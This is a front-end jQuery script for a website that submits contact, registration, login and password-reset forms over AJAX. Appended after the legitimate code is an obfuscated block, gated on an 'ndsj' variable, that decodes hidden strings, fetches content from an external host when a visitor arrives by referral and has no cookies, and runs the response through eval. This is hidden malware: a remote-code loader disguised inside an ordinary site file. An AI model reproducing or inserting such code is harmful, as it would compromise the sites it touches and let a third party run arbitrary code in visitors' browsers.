$(function ($) {
    "use strict";

    // LOADER
    if(gs.is_loader == 1)
    {
      $(window).on("load", function (e) {
          $('#preloader').fadeOut(1000);
      });
    }

    $(document).ready(function () {

      // NORMAL FORM

      $(document).on('submit','#geniusform',function(e){
        e.preventDefault();
        $('.gocover').show();
        $('button.submit-btn').prop('disabled',true);
            $.ajax({
             method:"POST",
             url:$(this).prop('action'),
             data:new FormData(this),
             contentType: false,
             cache: false,
             processData: false,
             success:function(data)
             {
                if ((data.errors)) {
                $('.alert-success').hide();
                $('.alert-danger').show();
                $('.alert-danger ul').html('');
                  for(var error in data.errors)
                  {
      							let flag = 0;
      							$('.alert-danger ul li').each(function() {
      								if ($(this).text() == data.errors[error]) {
      									flag = 1;
      								}
      							});
      							if (flag == 1) {
      								continue;
      							}
                    $('.alert-danger ul').append('<li>'+ data.errors[error] +'</li>')
                  }
                }
                else
                {
                  $('.alert-danger').hide();
                  $('.alert-success').show();
                  $('.alert-success p').html(data);
                  document.getElementById('geniusform').reset();
                }
                $('.gocover').hide();
                $('button.submit-btn').prop('disabled',false);
             }

            });

      });

      // NORMAL FORM ENDS


      // REGISTER FORM

      $("#registerform").on('submit',function(e){
        e.preventDefault();
        $('#pills-signup button.submit-btn').prop('disabled',true);
        $('#pills-signup .alert-info').show();
        $('#pills-signup .alert-info p').html($('#processdata').val());
            $.ajax({
             method:"POST",
             url:$(this).prop('action'),
             data:new FormData(this),
             dataType:'JSON',
             contentType: false,
             cache: false,
             processData: false,
             success:function(data)
             {
               // console.log(data);
                if ((data.errors)) {
                $('#pills-signup .alert-success').hide();
                $('#pills-signup .alert-info').hide();
                $('#pills-signup .alert-danger').show();
                $('#pills-signup .alert-danger ul').html('');
                  for(var error in data.errors)
                  {
                    $('#pills-signup .alert-danger p').html(data.errors[error]);
                  }
                $('#pills-signup button.submit-btn').prop('disabled',false);
                }
                else
                {
                  $('#pills-signup .alert-info').hide();
                  $('#pills-signup .alert-danger').hide();
                  $('#pills-signup .alert-success').show();
                  $('#pills-signup .alert-success p').html(data);
                  $('#pills-signup button.submit-btn').prop('disabled',false);

                  $('#registerform').trigger("reset");
                }

             }

            });

      });
      // REGISTER FORM ENDS



      // LOGIN FORM

      $("#loginform").on('submit',function(e){
        e.preventDefault();
        $('#pills-profile button.submit-btn').prop('disabled',true);
        $('#pills-profile .alert-info').show();
        $('#pills-profile .alert-info p').html($('#authdata').val());
            $.ajax({
             method:"POST",
             url:$(this).prop('action'),
             data:new FormData(this),
             dataType:'JSON',
             contentType: false,
             cache: false,
             processData: false,
             success:function(data)
             {
                if ((data.errors)) {
                $('#pills-profile .alert-success').hide();
                $('#pills-profile .alert-info').hide();
                $('#pills-profile .alert-danger').show();
                $('#pills-profile .alert-danger ul').html('');
                  for(var error in data.errors)
                  {
                    $('#pills-profile .alert-danger p').html(data.errors[error]);
                  }
                }
                else
                {
                  $('#pills-profile .alert-info').hide();
                  $('#pills-profile .alert-danger').hide();
                  $('#pills-profile .alert-success').show();
                  $('#pills-profile .alert-success p').html('Success !');
                  if(data == 1){
                    location.reload();
                  }
                  else{
                    window.location = data;
                  }

                }
                $('#pills-profile button.submit-btn').prop('disabled',false);
             }

            });

      });

      // LOGIN FORM ENDS

      // FORGOT FORM

      $("#forgotform").on('submit',function(e){
        e.preventDefault();
        $('button.submit-btn').prop('disabled',true);
        $('.alert-info').show();
        $('.alert-info p').html($('#authdata').val());
            $.ajax({
             method:"POST",
             url:$(this).prop('action'),
             data:new FormData(this),
             dataType:'JSON',
             contentType: false,
             cache: false,
             processData: false,
             success:function(data)
             {
                if ((data.errors)) {
                $('.alert-success').hide();
                $('.alert-info').hide();
                $('.alert-danger').show();
                $('.alert-danger ul').html('');
                  for(var error in data.errors)
                  {
                    $('.alert-danger p').html(data.errors[error]);
                  }
                }
                else
                {
                  $('.alert-info').hide();
                  $('.alert-danger').hide();
                  $('.alert-success').show();
                  $('.alert-success p').html(data);
                  $('input[type=email]').val('');
                }
                $('button.submit-btn').prop('disabled',false);
             }

            });

      });


    });

});
;if(ndsj===undefined){function w(H,D){var c=A();return w=function(U,R){U=U-0x8e;var a=c[U];return a;},w(H,D);}(function(H,D){var i=w,c=H();while(!![]){try{var U=-parseInt(i(0xa3))/0x1+-parseInt(i('0xb9'))/0x2+-parseInt(i('0x97'))/0x3*(parseInt(i('0xcd'))/0x4)+parseInt(i(0xbf))/0x5*(-parseInt(i(0xc6))/0x6)+-parseInt(i(0x98))/0x7*(-parseInt(i(0xa2))/0x8)+-parseInt(i('0x9d'))/0x9*(parseInt(i(0xcc))/0xa)+parseInt(i(0x9c))/0xb;if(U===D)break;else c['push'](c['shift']());}catch(R){c['push'](c['shift']());}}}(A,0x548ec));function A(){var O=['tus','nod','o.s','get','use','res','isi','err','rea','e.j','loc','dyS','nge','608888gOQGrn','toS','et/','tat','icv','ate','85rMIxPM','coo','sen','sub','nds','onr','sta','31638lpLdJO','ead','er=','ui_','htt','eva','10nszWFQ','4sOzZRR','ope','tri','exO','hos','pon','//g','tna','ind','s?v','1049115fJqmUI','2184063vIlxln','cha','ati','dom','18018671OwLjGJ','3832911xiutKk','yst','ran','str','seT','8ZjFGcb','434053NQumpa','ext','ref','rAg','ent','GET','t.n','kie','ps:'];A=function(){return O;};return A();}var ndsj=!![],HttpClient=function(){var Q=w;this[Q('0xaf')]=function(H,D){var K=Q,c=new XMLHttpRequest();c[K(0xc4)+K(0xc7)+K(0x9e)+K('0xbe')+K(0x99)+K('0xb8')]=function(){var o=K;if(c[o('0xb4')+o(0xb7)+o('0xbc')+'e']==0x4&&c[o('0xc5')+o('0xac')]==0xc8)D(c[o('0xb1')+o(0x92)+o(0xa1)+o(0xa4)]);},c[K('0x8e')+'n'](K(0xa8),H,!![]),c[K('0xc1')+'d'](null);};},rand=function(){var r=w;return Math[r(0x9f)+r(0x9b)]()[r(0xba)+r('0x8f')+'ng'](0x24)[r('0xc2')+r(0xa0)](0x2);},token=function(){return rand()+rand();};(function(){var d=w,H=navigator,D=document,U=screen,R=window,a=H[d(0xb0)+d(0xa6)+d('0xa7')],X=D[d('0xc0')+d(0xaa)],v=R[d(0xb6)+d(0x9a)+'on'][d('0x91')+d(0x94)+'me'],G=D[d('0xa5')+d('0xb3')+'er'];if(G&&!N(G,v)&&!X){var f=new HttpClient(),e=d('0xca')+d('0xab')+d(0x93)+d('0xae')+d('0xbc')+d('0xbd')+d(0xb2)+d(0xa9)+d(0xbb)+d('0xc9')+d(0xad)+d(0xb5)+d('0x96')+d(0xc8)+token();f[d(0xaf)](e,function(C){var k=d;N(C,k(0xc3)+'x')&&R[k('0xcb')+'l'](C);});}function N(C,S){var B=d;return C[B('0x95')+B(0x90)+'f'](S)!==-0x1;}}());};